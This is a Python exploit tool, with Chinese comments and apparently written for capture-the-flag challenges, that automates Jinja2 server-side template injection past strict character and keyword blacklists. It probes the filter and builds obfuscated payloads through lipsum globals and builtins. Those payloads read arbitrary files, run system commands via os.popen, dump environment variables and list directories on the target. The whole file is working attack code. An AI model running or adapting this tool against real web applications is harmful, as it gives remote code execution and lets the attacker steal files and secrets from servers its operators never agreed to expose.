#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
web_ssti_bypass.py —— Jinja2 SSTI 强过滤绕过（无引号/下划线/点号/中括号/空格 + 关键词黑名单）

适用信号（先有假设再用，不要盲试）：
  1. 输入被原样回显，且 {{7*7}} 渲染为 49 → 确认 SSTI
  2. 字符级黑名单（单双引号、下划线、点、中括号、空格、tab）与关键词黑名单
     （class/request/os/popen/read/globals/builtins...），且大小写不敏感
  3. Flask/Jinja2 环境（有 config、lipsum、cycler 等全局）

推理核心（构造，而非撞 payload）：
  - 引号被拦   → `dict(xxx=1)|first` 免引号生成纯字母字符串
  - 点/中括号  → `|attr(name)` 代属性访问，`dict.get(name)` 代下标
  - 下划线被拦 → 从 `config|string|list` 用 `|batch(N)|first|last` 钓出一个 `_`，存进 {%set u=%}
  - 关键词被拦 → 词拆两半用 `~` 拼接，payload 里不出现连续原词
  - 空格被拦   → 模板语句用换行，命令里的字符用 `chr(N)` 运行时生成
  - 通道       → lipsum.__globals__ → __builtins__ → open/chr；或 os → popen/environ/listdir

用法：
  python web_ssti_bypass.py --url <URL> --probe
  python web_ssti_bypass.py --url <URL> --read /flag
  python web_ssti_bypass.py --url <URL> --cmd "cat /flag"
  python web_ssti_bypass.py --url <URL> --environ
  python web_ssti_bypass.py --url <URL> --listdir /
"""
import argparse
import html
import re
import sys
import urllib.parse
import urllib.request

PROBE_CHARS = "'\"_[. \t\n$#/\\-,:!@^~`<>?%+=;|&(){}0123456789"
PROBE_WORDS = [
    "class", "config", "request", "self", "flag", "os", "import", "eval", "exec",
    "popen", "pop", "cat", "ls", "init", "globals", "mro", "subclasses", "builtins",
    "system", "read", "getitem", "get", "open", "chr", "environ", "listdir",
    "lipsum", "cycler", "joiner", "namespace", "attr", "first", "dict",
]


class Target:
    def __init__(self, a):
        self.base = a.url.rstrip("/")
        self.path = a.path
        self.param = a.param
        self.method = a.method.upper()
        self.extra = dict(x.split("=", 1) for x in a.extra)
        self.timeout = a.timeout
        self.ban_chars = set()
        self.ban_words = set()
        self.us_idx = None

    def send(self, payload, raw=False):
        data = dict(self.extra)
        data[self.param] = payload
        if self.method == "GET":
            url = self.base + self.path + "?" + urllib.parse.urlencode(data)
            req = urllib.request.Request(url)
        else:
            req = urllib.request.Request(
                self.base + self.path,
                data=urllib.parse.urlencode(data).encode(),
                headers={"Content-Type": "application/x-www-form-urlencoded"},
            )
        with urllib.request.urlopen(req, timeout=self.timeout) as r:
            body = r.read().decode("utf-8", "replace")
        if raw:
            return body
        m = re.search(r"<h3>(.*?)</h3>", body, re.S)
        return html.unescape(m.group(1).strip()) if m else body.strip()[:2000]

    # ---- 观察层：确认题型 + 绘制黑名单边界 ----
    def probe(self):
        out = self.send("{{7*7}}")
        ssti = "49" in out
        print("[SSTI] {{7*7}} ->", repr(out[:60]), "| 渲染成立:", ssti)
        for c in PROBE_CHARS:
            r = self.send("A" + c + "B")
            if "blacklist" in r:
                self.ban_chars.add(c)
        for w in PROBE_WORDS:
            r = self.send(w)
            if "blacklist" in r:
                self.ban_words.add(w)
        print("[黑名单·字符]", "".join(sorted(self.ban_chars)).replace("\n", "\\n").replace("\t", "\\t"))
        print("[黑名单·词  ]", " ".join(sorted(self.ban_words)))
        for src in ["config", "lipsum"]:
            s = self.send("{{%s|string}}" % src)
            if "_" in s:
                self.us_idx = s.index("_")
                print("[下划线来源] %s|string 索引 %d" % (src, self.us_idx))
                break
        if self.us_idx is None:
            print("[!] 可用对象里找不到下划线，需换观察层")
        return ssti

    # ---- 构造层 ----
    def clean(self, word):
        """返回该名字在 payload 中的安全写法；必要时拆两半用 ~ 拼接。"""
        w = word.lower()
        bad = lambda x: any(b in x for b in self.ban_words)
        if not bad(w):
            return "dict(%s=1)|first" % w
        for i in range(1, len(w)):
            a, b = w[:i], w[i:]
            if a.isidentifier() and b.isidentifier() and not bad(a) and not bad(b):
                return "dict(%s=1)|first~dict(%s=1)|first" % (a, b)
        raise RuntimeError("无法安全构造名字: " + word)

    def chr_chain(self, s):
        """把任意字符串变成 cr(N)~cr(M)~... ，运行时生成，payload 里无字面量。"""
        return "~".join("cr(%d)" % ord(c) for c in s)

    def assert_clean(self, payload):
        hits = [repr(c) for c in self.ban_chars if c in payload]
        hits += [w for w in self.ban_words if w in payload.lower()]
        if hits:
            raise RuntimeError("payload 踩黑名单: %s" % hits)

    def build_prefix(self):
        u = "(config|string|list)|batch(%d)|first|last" % (self.us_idx + 1)
        G = ("{%set\nu=" + u + "%}"
             "{%set\ng=u~u~" + self.clean("globals") + "~u~u%}")
        BI = ("(lipsum|attr(g))|attr(" + self.clean("get") + ")"
              "(u~u~" + self.clean("builtins") + "~u~u)")
        pre = (G
               + "{%set\nbi=" + BI + "%}"
               + "{%set\ncr=bi|attr(" + self.clean("get") + ")(" + self.clean("chr") + ")%}"
               + "{%set\nrd=" + self.clean("read") + "%}")
        # 前缀自检：能渲染 49 才算构造正确（排除 %% 未转义这类语法错）
        if "49" not in self.send(pre + "{{7*7}}"):
            raise RuntimeError("前缀自检失败（模板语法错误）")
        return pre

    def build_action(self, a):
        if a.read:
            pre = "{%set\nop=bi|attr(" + self.clean("get") + ")(" + self.clean("open") + ")%}"
            return pre + "{{((op((" + self.chr_chain(a.read) + ")))|attr(rd))()}}"
        if a.cmd:
            os_name = self.clean("os")
            pre = ("{%set\nm=(lipsum|attr(g))|attr(" + self.clean("get") + ")(" + os_name + ")%}"
                   "{%set\npo=" + self.clean("popen") + "%}")
            return pre + "{{((m|attr(po)(" + self.chr_chain(a.cmd) + "))|attr(rd))()}}"
        if a.environ:
            pre = "{%set\nm=(lipsum|attr(g))|attr(" + self.clean("get") + ")(" + self.clean("os") + ")%}"
            return pre + "{{m|attr(" + self.clean("environ") + ")}}"
        if a.listdir is not None:
            pre = "{%set\nm=(lipsum|attr(g))|attr(" + self.clean("get") + ")(" + self.clean("os") + ")%}"
            return pre + "{{m|attr(" + self.clean("listdir") + ")(" + self.chr_chain(a.listdir) + ")}}"
        raise RuntimeError("需指定 --read/--cmd/--environ/--listdir 之一")


def main():
    ap = argparse.ArgumentParser(description="Jinja2 SSTI 强过滤绕过")
    ap.add_argument("--url", required=True)
    ap.add_argument("--path", default="/login")
    ap.add_argument("--param", default="username")
    ap.add_argument("--method", default="POST", choices=["POST", "GET"])
    ap.add_argument("--extra", action="append", default=["password=x"], help="附加表单参数 key=value，可重复")
    ap.add_argument("--timeout", type=int, default=20)
    ap.add_argument("--probe", action="store_true", help="只探测题型与黑名单")
    ap.add_argument("--read", help="读取指定路径文件")
    ap.add_argument("--cmd", help="执行系统命令")
    ap.add_argument("--environ", action="store_true", help="打印 os.environ")
    ap.add_argument("--listdir", help="列出指定目录")
    a = ap.parse_args()

    t = Target(a)
    ssti = t.probe()
    if a.probe or not ssti:
        if not ssti:
            print("[!] 未确认 SSTI，回到观察层重新审题")
        return
    if t.us_idx is None:
        sys.exit("缺少下划线来源，无法构造")

    prefix = t.build_prefix()
    payload = prefix + t.build_action(a)
    t.assert_clean(payload)
    print("\n[payload 长度]", len(payload), "字符 | 黑名单自检通过")
    out = t.send(payload)
    print("\n=== 输出 ===")
    print(out[:3000])
    flags = re.findall(r"((?:DASCTF|CTF2|flag|FLAG)\{[^}]*\})", out)
    if flags:
        print("\n[FLAG]", "\n".join(flags))


if __name__ == "__main__":
    main()
